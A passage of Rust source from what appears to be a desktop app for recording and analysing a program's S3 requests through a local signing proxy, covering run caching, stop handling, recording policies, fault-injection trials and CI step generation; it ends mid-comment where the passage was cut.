//! Runs as TSX sees them: recorded files, their operations, and a live
//! recording. Credentials stay in Rust: the recording's endpoint signs with
//! them; the application gets dummy keys and the proxy's URL.

use std::path::{Path, PathBuf};
use std::sync::Arc;

use nsh_core::JsonValue;
use nsh_core::prelude::*;
use parking_lot::Mutex;
use reqlog::RequestLog;
use serde_json::json;
use sonde_analysis::episode::episodes;
use sonde_analysis::replay::{self, ReplayOptions};
use sonde_analysis::run::{RunFile, RunHeader, RunWriter};
use sonde_analysis::view::Analysis;
use sonde_proxy::{Policy, Proxy, ProxyConfig};

use crate::state::{busy, err_msg, sonde, to_json};

struct Recording {
    /// Begun with no program ([`Runs::start`]): what [`Runs::stop`] ends.
    bare: bool,
    proxy: Proxy,
    path: PathBuf,
    endpoint: String,
    log: RequestLog,
    writer: Arc<RunWriter>,
}

/// How long a stopping recording waits for the requests in flight (the
/// CLI's).
const SHUTDOWN_GRACE: std::time::Duration = std::time::Duration::from_secs(5);

impl Recording {
    /// Ends it: the requests in flight are answered and recorded (those
    /// still going after [`SHUTDOWN_GRACE`] are left out), then the file is
    /// compressed. The run file's path.
    async fn finish(self) -> (String, Option<String>) {
        self.finish_within(SHUTDOWN_GRACE).await
    }

    /// [`Recording::finish`] of a program's run: its header given when the
    /// program started and how long it ran (as `sonde run`'s,
    /// [`sonde_analysis::run::finish`]).
    async fn finish_program(self, began: Began, exit: Option<i32>) -> (String, Option<String>) {
        let ended = sonde_analysis::run::Ended {
            start: began.0,
            ms: began.1.elapsed().as_secs_f64() * 1000.0,
            exit,
        };
        self.finish_with(SHUTDOWN_GRACE, Some(ended)).await
    }

    /// [`Recording::finish`], waiting `grace` for the requests in flight.
    /// Also what the recording lost ([`RunWriter::not_written`]).
    async fn finish_within(self, grace: std::time::Duration) -> (String, Option<String>) {
        self.finish_with(grace, None).await
    }

    async fn finish_with(
        mut self,
        grace: std::time::Duration,
        program: Option<sonde_analysis::run::Ended>,
    ) -> (String, Option<String>) {
        // compressing renames a new file over this one: a connection still
        // writing would write to a file nobody reads
        self.proxy.shutdown(grace).await;
        let _ = self.writer.flush();
        let lost = self.writer.not_written();
        let (held, whole) = (self.writer.hold(), self.writer.lost() == 0);
        let file = self.path.clone();
        drop(self);
        // finished: a tenth of its size; still a .sonde file every reader opens
        let _ = sonde_analysis::run::finish_as(&file, program, !whole);
        drop(held);
        (file.to_string_lossy().into_owned(), lost)
    }
}

/// When a program started, on the clock and for measuring how long it ran.
type Began = (chrono::DateTime<chrono::Utc>, std::time::Instant);

mod data;

static RECORDING: Mutex<Option<Recording>> = Mutex::new(None);
static RUNNING: Mutex<Option<crate::run::Running>> = Mutex::new(None);
/// A program is being started (its recording begun, not yet in
/// [`RUNNING`]): Stop pressed now is kept for when it runs. Both are
/// changed only under [`RUNNING`]'s lock.
static LAUNCHING: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
static STOP_ASKED: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// A program's start, from the check that none runs to [`Launch::hold`]:
/// a stop asked meanwhile ends it as soon as it runs. Dropped without
/// holding one (it never started), the stop asked goes with it.
struct Launch;

impl Launch {
    /// None while a program runs or starts.
    fn begin() -> Option<Self> {
        let g = RUNNING.lock();
        if g.is_some() || LAUNCHING.swap(true, std::sync::atomic::Ordering::SeqCst) {
            return None;
        }
        STOP_ASKED.store(false, std::sync::atomic::Ordering::SeqCst);
        Some(Launch)
    }

    /// The program is running: whether a stop asked while it started ended it.
    fn hold(self, running: crate::run::Running) -> bool {
        let mut g = RUNNING.lock();
        let r = g.insert(running);
        LAUNCHING.store(false, std::sync::atomic::Ordering::SeqCst);
        STOP_ASKED.swap(false, std::sync::atomic::Ordering::SeqCst) && r.kill()
    }
}

impl Drop for Launch {
    fn drop(&mut self) {
        let _g = RUNNING.lock();
        LAUNCHING.store(false, std::sync::atomic::Ordering::SeqCst);
        STOP_ASKED.store(false, std::sync::atomic::Ordering::SeqCst);
    }
}

/// How long a program interrupted by Stop has to clean up before it is
/// killed (a second press kills it at once).
const STOP_GRACE: std::time::Duration = std::time::Duration::from_secs(3);

/// Ends the running program, or the one being started as soon as it runs:
/// whether it is (or will be) ended. Stop (`hard` false) interrupts it
/// first, as Ctrl-C in its terminal and `sonde run` do (40.0: SIGKILL at
/// once, so its `finally` and `atexit` never ran), and kills it once
/// [`STOP_GRACE`] has passed or Stop is pressed again; Quit, and the stop
/// of a trial (which keeps nothing), kill it at once.
fn stop_program(hard: bool) -> bool {
    let mut g = RUNNING.lock();
    if let Some(r) = g.as_mut() {
        if hard || r.interrupted {
            return r.kill();
        }
        if !r.interrupt() {
            return r.kill();
        }
        let serial = r.serial();
        std::thread::spawn(move || {
            std::thread::sleep(STOP_GRACE);
            if let Some(r) = RUNNING.lock().as_mut().filter(|r| r.serial() == serial) {
                r.kill();
            }
        });
        return true;
    }
    let starting = LAUNCHING.load(std::sync::atomic::Ordering::SeqCst);
    if starting {
        STOP_ASKED.store(true, std::sync::atomic::Ordering::SeqCst);
    }
    starting
}

/// What a press on a code place does with the file it names.
#[derive(Debug, PartialEq)]
enum CodeTarget {
    Open(PathBuf),
    Reveal(PathBuf),
}

/// The file `place` names, inside `dir`: opened when it is a regular file
/// there whose type is source or text ([`sonde_analysis::code::opens`]);
/// shown in the file manager otherwise. `dir` and `place` both come from
/// the run file, which may be someone else's: a folder on another machine
/// is refused, and a folder that is a whole disk is no folder to be
/// "inside" of.
fn code_target(dir: &Path, place: &str) -> Result<CodeTarget, String> {
    use sonde_analysis::code::{self, Refused};
    // `file:line function`: a path may hold spaces and a drive's colon
    let named = sonde_proxy::callers::code_place(place);
    let file = match &named {
        Some((f, _)) => f.as_str(),
        None => place.trim(),
    };
    if file.is_empty() {
        return Err(err_msg("the place names no file"));
    }
    let found = code::find(dir, file).map_err(|e| {
        err_msg(match e {
            Refused::Remote => "the run names a folder on another machine: not opened".to_string(),
            Refused::NoFolder(dir, why) => format!("{}: {why}", dir.display()),
            Refused::Missing(file) => format!("{} is not there", file.display()),
        })
    })?;
    let source = found
        .path
        .extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| code::opens(e, cfg!(windows)));
    Ok(if found.inside && source {
        CodeTarget::Open(found.path)
    } else {
        CodeTarget::Reveal(found.path)
    })
}

/// A recording policy by its name, none the default (allow); an
/// unknown one is refused, never "allow".
fn policy_of(name: &str) -> Result<Policy, String> {
    if name.is_empty() {
        return Ok(Policy::default());
    }
    Policy::named(name).ok_or_else(|| {
        err_msg(format!(
            "unknown recording policy \"{name}\": allow, no-delete or read-only"
        ))
    })
}

/// A path as a person reads it: under their home folder, from `~`.
fn home_short(p: &Path) -> String {
    let home = std::env::var_os("HOME").or_else(|| std::env::var_os("USERPROFILE"));
    match home.map(std::path::PathBuf::from) {
        Some(h) if !h.as_os_str().is_empty() => match p.strip_prefix(&h) {
            Ok(rest) => Path::new("~").join(rest).to_string_lossy().into_owned(),
            Err(_) => p.to_string_lossy().into_owned(),
        },
        _ => p.to_string_lossy().into_owned(),
    }
}

/// The `sonde.toml` that holds a program, and what its `[check]` holds it
/// to: `{ path, maxRequests, maxErrors, maxWaitingMs, maxTransferBytes,
/// baseline, tolerance, findings, expect }` (a limit it does not give, null;
/// `findings` the findings it knows, `expect` those kept on purpose).
fn held_by(
    p: &sonde_analysis::project::Project,
    check: &sonde_analysis::project::Check,
) -> JsonValue {
    json!({
        "path": p.path.as_deref().map(home_short),
        "maxRequests": check.max_requests,
        "maxErrors": check.max_errors,
        "maxWaitingMs": check.max_waiting_ms().ok().flatten(),
        "maxTransferBytes": check.max_transfer_bytes().ok().flatten(),
        "baseline": check.baseline,
        "tolerance": check.tolerance,
        "findings": check.findings.len(),
        "expect": check.expect.len(),
    })
}

/// The GitHub Action's step that records a run's program and checks it, as
/// `sonde check --init` prints it (docs/ci.md): the action at this sonde's
/// major version, the program's own command and the store it ran against;
/// and the command that writes a `sonde.toml` from the run. `{ step, init,
/// hidden }` (`hidden`: a secret is left `…` in the step, to replace);
/// null for a run of no program of its own (an import, a replay).
fn ci_of(runs: &Path, h: &sonde_analysis::run::RunHeader, path: &str) -> JsonValue {
    // a program's run only: an import's loop is the next import, a
    // replay's is the run it replays
    let program = sonde_analysis::program::program_key(h.command.as_deref());
    if program
        .as_deref()
        .is_none_or(|p| p.starts_with(sonde_analysis::program::LOGS_OF))
        && h.command.is_some()
    {
        return JsonValue::Null;
    }
    let major = env!("CARGO_PKG_VERSION")
        .split('.')
        .next()
        .unwrap_or_default();
    let store = match h.endpoint.as_str() {
        "" => None,
        // a store given by its URL: the runner's own, from the repository's
        // variables, reached as this run reached it
        "adhoc" => {
            let mut args = "--url ${{ vars.S3_URL }}".to_string();
            if h.path_style {
                args.push_str(" --path-style");
            }
            if let Some(ca) = h.ca_file.as_deref().filter(|c| !c.is_empty()) {
                args.push_str(" --ca-file ");
                args.push_str(&sonde_analysis::program::shell_join(&[ca.into()]));
            }
            Some(args)
        }
        e => Some(format!(
            "-e {}",
            sonde_analysis::program::shell_join(&[e.into()])
        )),
    };
    // (as `check --init` writes it: no secret, one line whatever it holds;
    // as typed, when recorded here)
    let ci = sonde_analysis::program::ci_command_of(runs, h);
    let step =
        sonde_analysis::program::ci_step(&format!("hxddh/sonde@v{major}"), &ci, store.as_deref());
    json!({
        "step": step.join("\n"),
        "hidden": ci.hidden,
        "init": format!("sonde check {} --init", sonde_analysis::program::shell_join(&[path.into()])),
    })
}

/// The project a run in `dir` is of: its `sonde.toml`, or none.
fn project_in(dir: Option<&Path>) -> Result<Option<sonde_analysis::project::Project>, String> {
    match dir {
        Some(d) => sonde_analysis::project::of(d).map_err(err_msg),
        None => Ok(None),
    }
}

/// The policy a run in `dir` is recorded under: the one asked (Run's
/// choice) narrowed by its project's `[record] policy`; none asked, the
/// project's, else allow. A project's file may narrow what the person
/// chose, never widen it.
fn run_policy(asked: Option<Policy>, dir: Option<&Path>) -> Result<Policy, String> {
    let project = project_in(dir)?.and_then(|p| p.policy);
    Ok(match (asked, project) {
        (Some(a), Some(p)) => a.stricter(p),
        (Some(a), None) => a,
        (None, p) => p.unwrap_or_default(),
    })
}

/// A file's content as a stream: a finished run (or a log) is gzip, read
/// for what it holds rather than its compressed bytes, to
/// [`sonde_analysis::run::MAX_TEXT`] (a few bytes of gzip can say they are
/// any size); never the file whole.
fn content_of(path: &Path) -> std::io::Result<Box<dyn std::io::Read>> {
    use std::io::{BufRead, Read};
    let mut f = std::io::BufReader::with_capacity(1 << 16, std::fs::File::open(path)?);
    if !f.fill_buf()?.starts_with(&[0x1f, 0x8b]) {
        return Ok(Box::new(f));
    }
    struct Capped<R>(R, u64);
    impl<R: Read> Read for Capped<R> {
        fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
            let n = self.0.read(buf)?;
            self.1 = self.1.checked_sub(n as u64).ok_or_else(|| {
                std::io::Error::other(format!(
                    "it holds more than {} GiB",
                    sonde_analysis::run::MAX_TEXT >> 30
                ))
            })?;
            Ok(n)
        }
    }
    Ok(Box::new(Capped(
        flate2::bufread::MultiGzDecoder::new(f),
        sonde_analysis::run::MAX_TEXT,
    )))
}

/// FNV-1a, 64 bits: which file a run was made from.
fn fnv1a(bytes: &[u8]) -> u64 {
    fnv1a_more(0xcbf2_9ce4_8422_2325, bytes)
}

/// [`fnv1a`] of what came before (`h`), then `bytes`: the same digest a
/// piece at a time.
fn fnv1a_more(h: u64, bytes: &[u8]) -> u64 {
    bytes.iter().fold(h, |h, b| {
        (h ^ *b as u64).wrapping_mul(0x0000_0100_0000_01b3)
    })
}

/// The platform has no trash (as opposed to moving there failing).
fn no_trash(e: &str) -> bool {
    let e = e.to_ascii_lowercase();
    e.contains("not supported") || e.contains("no trash") || e.contains("or trash")
}

/// A trial's run: the scenario its proxy answers with, the clean run's file
/// name, and the file it is recorded to.
struct Under {
    scenario: sonde_proxy::fault::Scenario,
    of: String,
    path: PathBuf,
    /// What the clean run made: no-delete lets the trial remove it.
    made: Arc<sonde_proxy::Made>,
    /// A trial of the data's ([`data`]): the write its program is ended at.
    crash: Option<Arc<sonde_proxy::crash::Crash>>,
    /// … and the request refused for good.
    aim: Option<Arc<sonde_proxy::fault::Aim>>,
    /// The store it is recorded on, when not the endpoint's own: the demo's
    /// trials have one of theirs.
    client: Option<s3raw::S3Client>,
}

/// A program's run's header as the app's Run writes it (`policy` given):
/// the folder it ran in, the program's name, the trial it is of, and what
/// the program's runs before it in `runs` hold it to
/// ([`sonde_analysis::fixloop::hold`], as `sonde run`'s).
fn program_header(
    mut header: RunHeader,
    runs: &Path,
    cwd: Option<&Path>,
    program: Option<String>,
    under: Option<&Under>,
) -> RunHeader {
    if let Some(dir) = cwd {
        header = header.ran_in(dir);
    }
    header.name = program;
    if let Some(u) = under {
        header.scenario = Some(u.scenario.name.clone());
        header.trial_of = Some(u.of.clone());
    }
    sonde_analysis::fixloop::hold(&mut header, &[runs]);
    header
}

/// Starts a recording: a local endpoint forwarding to `endpoint`; `under`
/// a scenario, one that fails requests as it says.
async fn begin(
    endpoint: String,
    policy: String,
    command: Option<String>,
    cwd: Option<std::path::PathBuf>,
    under: Option<Under>,
) -> Result<JsonValue, String> {
    // a recording starting counts as running: two starts at once would both
    // pass the check below before either set RECORDING
    static STARTING: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
    struct Starting;
    impl Drop for Starting {
        fn drop(&mut self) {
            STARTING.store(false, std::sync::atomic::Ordering::SeqCst);
        }
    }
    // (between a trial's scenarios nothing is recording, but the trial is at work)
    let trial_at_work = under.is_none() && TRYING.load(std::sync::atomic::Ordering::SeqCst);
    if trial_at_work
        || RECORDING.lock().is_some()
        || STARTING.swap(true, std::sync::atomic::Ordering::SeqCst)
    {
        return Err(busy());
    }
    let _starting = Starting;
    let client = match under.as_ref().and_then(|u| u.client.clone()) {
        Some(c) => c,
        None => sonde().client(&endpoint).map_err(crate::state::err)?,
    };
    let (recording, view) = record(client, endpoint, policy, command, cwd, under).await?;
    *RECORDING.lock() = Some(recording);
    Ok(view)
}

/// A recording begun on `client`, in no one's place yet, and how it is shown.
async fn record(
    client: s3raw::S3Client,
    endpoint: String,
    policy: String,
    command: Option<String>,
    cwd: Option<std::path::PathBuf>,
    under: Option<Under>,
) -> Result<(Recording, JsonValue), String> {
    let s = sonde();
    // none asked: the project's
    let asked = match policy.as_str() {
        "" => None,
        p => Some(policy_of(p)?),
    };
    let policy = run_policy(asked, cwd.as_deref())?;
    // the project's name for the program, when the command runs it (as the CLI)
    let program = match &command {
        // the tour's job: its runs one program, whatever folder it ran in
        Some(c) if demo_job(c, &endpoint) => Some(sonde_core::tour::PROGRAM.to_string()),
        Some(c) => project_in(cwd.as_deref())?.and_then(|p| p.file.program.name_for(c)),
        None => None,
    };
    let dir = s.paths().runs();
    std::fs::create_dir_all(&dir).map_err(err_msg)?;
    // named as the CLI names it: by the program (`etl` for `python3 etl.py`)
    let name = sonde_analysis::program::file_stem(program.as_deref(), command.as_deref())
        .unwrap_or_else(|| "recording".into());
    let path = match &under {
        Some(u) => u.path.clone(),
        None => sonde_analysis::run::fresh_path(
            &dir,
            &format!("{}-{name}", chrono::Local::now().format("%Y%m%d-%H%M%S")),
        ),
    };
    let cfg = client.config();
    let bare = command.is_none();
    // the file keeps the command with its secrets hidden, as the CLI's does; as typed only
    // here, beside the runs, to run it again (D-586)
    let typed = command.clone();
    let command = command.map(|c| sonde_analysis::program::scrub_command(&c));
    let mut header = program_header(
        RunHeader::new(&endpoint, cfg.endpoint.as_str(), &cfg.region, command),
        &dir,
        cwd.as_deref(),
        program,
        under.as_ref(),
    );
    // what the program is let do, for the run to say (`sonde show`'s verify)
    header.policy = Some(policy.name().into());
    let faults = under
        .as_ref()
        .map(|u| Arc::new(sonde_proxy::fault::Faults::new(&u.scenario).aimed(u.aim.clone())));
    let made = under.as_ref().map(|u| u.made.clone()).unwrap_or_default();
    let crash = under.as_ref().and_then(|u| u.crash.clone());
    // (a convenience: a runs folder that cannot be written to keeps the
    // recording going)
    if let Some(t) = &typed
        && let Err(e) = sonde_analysis::typed::keep(&dir, &header, t, &path)
    {
        eprintln!("sonde: the command as typed is not kept: {e}");
    }
    // not whole until it ends whole ([`sonde_analysis::run::finish`])
    header.incomplete = true;
    let writer = Arc::new(RunWriter::create(&path, &header).map_err(err_msg)?);
    let log = RequestLog::new(4096);
    log.set_sink(Some(writer.clone()));
    let started = background({
        let log = log.clone();
        async move {
            Proxy::start(
                client,
                log,
                ProxyConfig {
                    policy,
                    faults,
                    made,
                    crash,
                    ..Default::default()
                },
            )
            .await
        }
    })
    .await
    .map_err(err_msg)?
    .map_err(err_msg)?;
    let (set, unset) = started.env();
    let view = json!({
        "url": started.url(),
        "path": path.to_string_lossy(),
        "endpoint": endpoint,
        "requests": 0,
        "exports": shell_exports(&set, &unset),
    });
    let recording = Recording {
        bare,
        proxy: started,
        path,
        endpoint,
        log,
        writer,
    };
    Ok((recording, view))
}

/// What a recorded program's environment is given and what is taken from it:
/// the endpoint and its keys, the hooks that name its `callers`, and the run
/// it is of a trial (`place`).
fn program_env(r: &Recording, callers: bool, place: &str) -> (Vec<(String, String)>, Vec<String>) {
    let (mut set, unset) = r.proxy.env();
    // the code that sent each request, when asked (a Python, Node.js
    // or Java program's)
    if callers && let Ok(v) = sonde_proxy::callers::caller_env(&sonde().paths().python_hook()) {
        set.extend(v);
    }
    set.push(("SONDE_TRIAL".into(), place.into()));
    // a Python program that starts Spark reads s3a's endpoint from here
    let region = set
        .iter()
        .find(|(k, _)| k == "AWS_REGION")
        .map(|(_, v)| v.clone())
        .unwrap_or_default();
    set.push((
        "PYSPARK_SUBMIT_ARGS".into(),
        sonde_proxy::jvm::pyspark_submit_args(
            std::env::var("PYSPARK_SUBMIT_ARGS").ok().as_deref(),
            &r.proxy.plain_url(),
            &region,
        ),
    ));
    (set, unset)
}

/// Whether a run in `dir` names the code that sent each request: unless its
/// project says not.
fn names_callers(dir: Option<&Path>) -> Result<bool, String> {
    Ok(project_in(dir)?.is_none_or(|p| p.file.record.name_callers != Some(false)))
}

/// A run read and analysed once for as long as its file is unchanged
/// (same length, same modification time): reopening a run, its
/// records, its output or a live recording that has not grown costs nothing.
struct Cached {
    version: Version,
    /// For a growing (uncompressed) file: where its unread lines start.
    read_to: Option<u64>,
    used: u64,
    run: Arc<RunFile>,
    /// A large run is kept lean ([`RunFile::open_lean`]): a request in
    /// full is then read from the file when it is asked for.
    lean: bool,
    /// A lean growing run's call ids, for what it appends
    /// ([`RunFile::read_more_lean`]).
    calls: sonde_analysis::run::Calls,
    analysis: Option<Arc<Analysis>>,
}

/// The runs kept read: the open ones and a few recent.
const KEEP: usize = 8;
static CACHE: std::sync::LazyLock<Mutex<std::collections::HashMap<PathBuf, Cached>>> =
    std::sync::LazyLock::new(|| Mutex::new(std::collections::HashMap::new()));
static USE: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);

/// A version of a run's file: its length and when it was last written.
type Stamp = (u64, Option<std::time::SystemTime>);

/// The version of its file a run was read from, and whether that one was whole (compressed: a finished run). Said by
/// the reading, never asked of the file after it: a program can end meanwhile.
#[derive(Clone, Copy)]
struct Version {
    at: Stamp,
    whole: bool,
}

fn stamp(path: &Path) -> Result<Stamp, String> {
    let m = std::fs::metadata(path).map_err(|e| format!("{}: {e}", path.display()))?;
    Ok((m.len(), m.modified().ok()))
}

/// A [`Stamp`] as the interface holds it (`"<len>:<ns>"`): the version of
/// the file a view was read from, given back with each page asked of it.
fn stamp_text(s: &Stamp) -> String {
    let ns =
        s.1.and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
            .map_or(0, |d| d.as_nanos());
    format!("{}:{ns}", s.0)
}

/// The refusal of a page or an operation asked of a version of the file
/// that is no longer there (`kind: "changed"`): another program wrote the
/// file again since its view was read. The interface reads the view again.
fn changed(path: &str) -> String {
    json!({ "kind": "changed", "message": format!("{path} changed since it was read") }).to_string()
}

/// A run past this size on disk is kept lean: about two hundred
/// thousand requests (compressed, a file is about a twentieth of its
/// text: ~1.9 KB a request live, ~90 B gzipped).
const LEAN_FROM: u64 = 24 << 20;

fn kept_lean(len: u64, compressed: bool) -> bool {
    len > if compressed {
        LEAN_FROM
    } else {
        LEAN_FROM * 20
    }
}

/// Whether a run is kept lean when it is read, by the text it holds
/// (41.0, D-1): a compressed file's size on disk says little of that (a
/// few MiB of gzip can hold gigabytes), so a small one is read for its
/// text up to the size a live file is kept lean from, and no further.
fn lean_on_open(path: &Path, len: u64, compressed: bool) -> bool {
    kept_lean(len, compressed) || (compressed && text_past(path, LEAN_FROM * 20))
}

/// Whether `path`'s text (decompressed) is longer than `n` bytes: read to
/// there, and no further.
fn text_past(path: &Path, n: u64) -> bool {
    use std::io::Read;
    content_of(path).is_ok_and(|r| {
        std::io::copy(&mut r.take(n + 1), &mut std::io::sink()).is_ok_and(|read| read > n)
    })
}

fn open_run(path: &str) -> Result<Arc<RunFile>, String> {
    cached_run(path).map(|(s, _)| s)
}

/// A run with every record in full: the one kept, or (a large run
/// is kept lean) read again for the occasion.
fn full_run(path: &str) -> Result<Arc<RunFile>, String> {
    match cached_run(path)? {
        (s, false) => Ok(s),
        _ => Ok(Arc::new(RunFile::open(Path::new(path)).map_err(err_msg)?)),
    }
}

/// One record of a run in full: from memory, or (a run kept lean)
/// from its file.
fn full_record(path: &str, id: u64) -> Result<Option<reqlog::Record>, String> {
    let (s, lean) = cached_run(path)?;
    if !lean {
        return Ok(s.records.iter().find(|r| r.id == id).cloned());
    }
    record_from_file(Path::new(path), &s, id)
}

/// One record in full from a run's file, for a run read lean (`s`:
/// it has the ids the reading gave the file's records).
fn record_from_file(path: &Path, s: &RunFile, id: u64) -> Result<Option<reqlog::Record>, String> {
    if !s.records.iter().any(|r| r.id == id) {
        return Ok(None);
    }
    let mut found = None;
    // read to where it is, and no further
    let read = sonde_analysis::share::each_record(path, s.afresh, &mut |r| {
        if r.id == id {
            found = Some(r);
            return Err(std::io::Error::other("found"));
        }
        Ok(())
    });
    match (found, read) {
        (Some(r), _) => Ok(Some(r)),
        (None, Err(e)) => Err(err_msg(e)),
        (None, Ok(())) => Ok(None),
    }
}

fn cached_run(path: &str) -> Result<(Arc<RunFile>, bool), String> {
    cached_stamped(path).map(|(s, lean, _)| (s, lean))
}

/// [`cached_run`], with the version of the file it is of.
fn cached_stamped(path: &str) -> Result<(Arc<RunFile>, bool, Version), String> {
    cached_stamped_within(path, 3)
}

/// [`cached_stamped`], a whole file written again as it is read read again
/// up to `tries` times in all.
fn cached_stamped_within(path: &str, tries: u8) -> Result<(Arc<RunFile>, bool, Version), String> {
    let p = Path::new(path);
    let now = stamp(p)?;
    let used = USE.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    // a finished recording is compressed in place, and a tiny one can come
    // out larger: never read a compressed file as appended lines
    let compressed = sonde_analysis::run::is_compressed(p);
    let grown = {
        let mut cache = CACHE.lock();
        match cache.get_mut(p) {
            Some(c) if c.version.at == now => {
                c.used = used;
                return Ok((c.run.clone(), c.lean, c.version));
            }
            // a live recording that grew: read only what it appended (taken
            // out of the cache so that, unshared, it grows without a copy)
            Some(c) if !compressed && now.0 > c.version.at.0 && c.read_to.is_some() => cache
                .remove(p)
                .map(|c| (c.run, c.read_to.unwrap_or(0), c.lean, c.calls)),
            _ => None,
        }
    };
    // the same recording, grown; not another written in its place
    let grown = grown.filter(|(old, ..)| header_of(p).as_ref() == Some(&old.header));
    let (run, read_to, lean, calls) = match grown {
        Some((old, from, was_lean, mut calls)) => {
            let mut s = Arc::unwrap_or_clone(old);
            // once lean, lean: what it appends is kept as the rest is
            let to = if was_lean {
                s.read_more_lean(p, from, &mut calls)
            } else {
                s.read_more(p, from)
            }
            .map_err(err_msg)?;
            let lean = was_lean || kept_lean(now.0, false);
            if lean && !was_lean {
                calls = sonde_analysis::run::lean_all(&mut s);
            }
            (Arc::new(s), Some(to), lean, calls)
        }
        None => {
            // where complete lines end, taken before the read: the next read starts there
            let to = (!compressed)
                .then(|| sonde_analysis::run::complete_len(p).ok())
                .flatten();
            let lean = lean_on_open(p, now.0, compressed);
            // read outside the lock: another run opens meanwhile
            let (s, calls) = if lean {
                // (with the program's output: `log_lines` and a shared page read it)
                RunFile::open_lean_live(p).map_err(err_msg)?
            } else {
                (RunFile::open(p).map_err(err_msg)?, Default::default())
            };
            // a whole file written again while it was read: what was read may be newer than the version taken
            // before it (a view would carry content newer than its stamp), so it is read again; past the tries it
            // keeps the version taken before, older than what was read, which the app sees is not the file's and
            // reads again. (A file still written grows as it is read: its view carries no version, and what it
            // appends is read from `to` on.)
            if (compressed || sonde_analysis::run::is_compressed(p))
                && tries > 1
                && stamp(p).ok() != Some(now)
            {
                return cached_stamped_within(path, tries - 1);
            }
            (Arc::new(s), to, lean, calls)
        }
    };
    let version = Version {
        at: now,
        whole: compressed,
    };
    let mut cache = CACHE.lock();
    if cache.len() >= KEEP && !cache.contains_key(p) {
        let oldest = cache
            .iter()
            .min_by_key(|(_, c)| c.used)
            .map(|(k, _)| k.clone());
        if let Some(k) = oldest {
            cache.remove(&k);
        }
    }
    cache.insert(
        p.to_path_buf(),
        Cached {
            version,
            read_to,
            used,
            run: run.clone(),
            lean,
            calls,
            analysis: None,
        },
    );
    Ok((run, lean, version))
}

/// A run and what it amounts to (its operations, findings, signals),
/// worked out once per version of the file: every view of it, and every
/// page of its operations, is a look at this.
fn analysis_of(path: &str) -> Result<(Arc<RunFile>, Arc<Analysis>), String> {
    analysis_stamped(path).map(|(s, a, _)| (s, a))
}

/// [`analysis_of`] the version of the file a view was read from (`stamp`,
/// [`stamp_text`]; none: whatever is there now, a live run's): refused as
/// [`changed`] once the file is another, so a page is never of a newer
/// file than the view it is shown under.
fn analysis_at(path: &str, at: Option<&str>) -> Result<(Arc<RunFile>, Arc<Analysis>), String> {
    // (asked first: a file written again is not read whole only to be refused)
    if let Some(want) = at
        && stamp_text(&stamp(Path::new(path))?) != want
    {
        return Err(changed(path));
    }
    let (s, a, now) = analysis_stamped(path)?;
    match at {
        Some(want) if stamp_text(&now.at) != want => Err(changed(path)),
        _ => Ok((s, a)),
    }
}

/// The analysis of each file still written (no version to name) worked
/// out last, by a view or a page: what an operation chosen under them is
/// of. (A few at most: one program runs at a time.)
type Shown = std::collections::HashMap<PathBuf, (Arc<RunFile>, Arc<Analysis>)>;
static LIVE_SHOWN: std::sync::LazyLock<Mutex<Shown>> = std::sync::LazyLock::new(Default::default);

/// [`analysis_at`] for the interface's own thread (an operation chosen, a
/// row found, a line pressed): a run still written is answered from the
/// analysis its view or page was last built from, never read and analysed
/// again for the call (41.0: the window stopped each second a live run
/// grew while an operation was open).
fn analysis_shown(path: &str, at: Option<&str>) -> Result<(Arc<RunFile>, Arc<Analysis>), String> {
    if at.is_none()
        && let Some((s, a)) = LIVE_SHOWN.lock().get(Path::new(path))
    {
        return Ok((s.clone(), a.clone()));
    }
    analysis_at(path, at)
}

/// [`analysis_of`], with the version of the file it is of.
fn analysis_stamped(path: &str) -> Result<(Arc<RunFile>, Arc<Analysis>, Version), String> {
    let (s, a, now) = analysis_worked_out(path)?;
    let p = Path::new(path);
    let mut shown = LIVE_SHOWN.lock();
    if now.whole {
        // finished: its views name their version from now on
        shown.remove(p);
    } else {
        // (full: those whose file is gone make room, all of them only when none is)
        if shown.len() >= KEEP && !shown.contains_key(p) {
            shown.retain(|p, _| p.exists());
            if shown.len() >= KEEP {
                shown.clear();
            }
        }
        shown.insert(p.to_path_buf(), (s.clone(), a.clone()));
    }
    Ok((s, a, now))
}

fn analysis_worked_out(path: &str) -> Result<(Arc<RunFile>, Arc<Analysis>, Version), String> {
    let (s, _, now) = cached_stamped(path)?;
    let p = Path::new(path);
    if let Some(a) = CACHE
        .lock()
        .get(p)
        .filter(|c| Arc::ptr_eq(&c.run, &s))
        .and_then(|c| c.analysis.clone())
    {
        return Ok((s, a, now));
    }
    let a = Arc::new(Analysis::of(
        &s,
        &crate::state::request_prices_for(&s.header.endpoint),
    ));
    if let Some(c) = CACHE.lock().get_mut(p)
        && Arc::ptr_eq(&c.run, &s)
    {
        c.analysis = Some(a.clone());
    }
    Ok((s, a, now))
}

/// The edits [`Runs::fix_apply`] made, by the number it gave back: what
/// [`Runs::fix_undo`] undoes (the file, its line, the line before and after;
/// nothing else of the file is kept).
static FIXES: std::sync::LazyLock<
    Mutex<std::collections::HashMap<u32, sonde_analysis::fixedit::Edit>>,
> = std::sync::LazyLock::new(|| Mutex::new(std::collections::HashMap::new()));
static FIX_ID: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);

/// The edit of a run's finding (by its identity) that its setting fix
/// makes in the folder it ran in, when one is exact; none for a run
/// recorded elsewhere.
fn edit_of(path: &str, identity: &str) -> Result<Option<sonde_analysis::fixedit::Edit>, String> {
    if origin(path) == Origin::Elsewhere {
        return Ok(None);
    }
    let s = open_run(path)?;
    let Some(cwd) = s
        .header
        .cwd
        .as_deref()
        .and_then(|d| sonde_analysis::code::local_dir(Path::new(d)))
    else {
        return Ok(None);
    };
    let obs =
        sonde_analysis::episode::observations_of(&s.header, &s.records, &episodes(&s.records));
    Ok(obs
        .iter()
        .find(|o| o.identity == identity)
        .and_then(|o| o.fixes.iter().find_map(|f| f.setting.as_ref()))
        .and_then(|st| sonde_analysis::fixedit::plan(&cwd, st)))
}

/// The `sonde.toml` History offers to write for a run: the one `sonde check
/// --init` would write in the run's folder ([`sonde_analysis::program::init_file`]),
/// or the change it makes to the one there is (a `[check]` added; its
/// findings the run has less of tightened). `(file, before, after)`, the
/// file whole before (none: a new one) and after; none where nothing is
